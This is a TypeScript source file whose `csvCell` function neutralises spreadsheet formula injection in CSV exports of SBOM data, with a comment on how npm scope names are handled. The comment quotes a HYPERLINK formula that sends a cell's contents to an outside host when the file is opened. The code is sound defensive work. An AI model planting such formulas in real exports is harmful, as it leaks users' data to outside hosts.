/**
 * CSV cells for values an SBOM supplied. Every CSV export goes through
 * `csvCell`, because a spreadsheet that opens the file reads a cell starting
 * with = + - or @ as a formula (OWASP "CSV Injection"): a package name like
 * `=HYPERLINK("http://example.org/?"&A1,"click")` would run when the export
 * is opened. Such a cell gets a leading single quote, which makes it text.
 * The same holds for a leading tab, CR or LF, which spreadsheets may skip,
 * and for the full-width forms of the four characters.
 *
 * npm scopes (`@types/node`) are names and stay as they are. Their pattern
 * leaves no room for a parenthesis, a pipe or a sheet reference, so no
 * function call, DDE link or external reference fits in one. What does fit
 * is arithmetic: `/`, `-` and `.` are name characters too, so `@a1/b1` is a
 * valid npm name and divides two cells once a spreadsheet opens the file.
 * A scope keeps its name only when none of its parts, split at those three
 * characters, reads as a cell reference (A1 or R1C1 style), a number or a
 * truth value;
 * otherwise it gets the quote like any formula. What remains can only name
 * a range a fresh workbook does not define.
 */

const FORMULA_START = /^[=+\-@\t\r\n＝＋－＠]/;
const NPM_SCOPED_NAME = /^@[a-z0-9][\w.-]*\/[\w.-]+$/i;
/** A part a spreadsheet reads as a cell reference (A1: one to three letters and a row; R1C1), a number or a truth value. */
const CELL_OR_NUMBER = /^(?:[a-z]{1,3}\d+|r\d*(?:c\d*)?|c\d*|\d.*|true|false)$/i;
/** Comma and semicolon (the list separator of many locales), tab, quotes, line breaks. */
const NEEDS_QUOTES = /[",;\t\n\r]/;

/** An npm scope none of whose parts reads as a cell or a number. Linear: one split, anchored patterns. */
function isPlainScope(value: string): boolean {
  return NPM_SCOPED_NAME.test(value) && !value.slice(1).split(/[/.-]/).some((part) => CELL_OR_NUMBER.test(part));
}

export function csvCell(value: string): string {
  const text = FORMULA_START.test(value) && !isPlainScope(value) ? `'${value}` : value;
  return NEEDS_QUOTES.test(text) ? `"${text.replaceAll('"', '""')}"` : text;
}
